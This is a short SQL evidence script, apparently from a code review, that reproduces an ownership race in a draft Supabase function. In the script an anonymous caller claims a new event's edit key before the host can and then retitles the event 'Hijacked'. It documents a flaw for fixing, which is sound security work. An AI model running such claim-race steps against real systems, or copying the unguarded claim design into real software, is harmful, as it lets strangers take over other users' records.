-- EVIDENCE ONLY, not part of run-all.sh. Reproduces the ownership race in the first edit-key draft
-- (claim_event_edit_key, PR #118 at 117dc5d): apply that draft (git show 7662561:supabase/proposals/20261129000000_event_edit_key_REVIEW_ONLY.sql)
-- on a scratch database, then run this file. Result on Nov 29: attacker_claimed t, host_claimed f, attacker_edited t, title Hijacked.
-- Reproduce: a host posts; before the server claims, another anonymous caller claims the key.
set role anon;
insert into public.events (title, host_name, description, location, event_date, start_time, end_time)
values ('Host event', 'Art Club', 'Details', 'Benson', (now() at time zone 'America/Los_Angeles')::date + 2, '10:00', '11:00');
reset role;
-- The attacker sees the new id in the public list (or the realtime notice) ...
select id as victim_id from public.events where title = 'Host event' \gset
set role anon;
select public.claim_event_edit_key(:'victim_id', repeat('e', 64)) as attacker_claimed;
-- ... and the host's own claim, a moment later, is refused.
select public.claim_event_edit_key(:'victim_id', repeat('a', 64)) as host_claimed;
-- The attacker can now change the host's event.
select public.update_event_with_key(:'victim_id', repeat('e', 64), '{"title":"Hijacked"}') as attacker_edited;
reset role;
select title from public.events where id = :'victim_id';
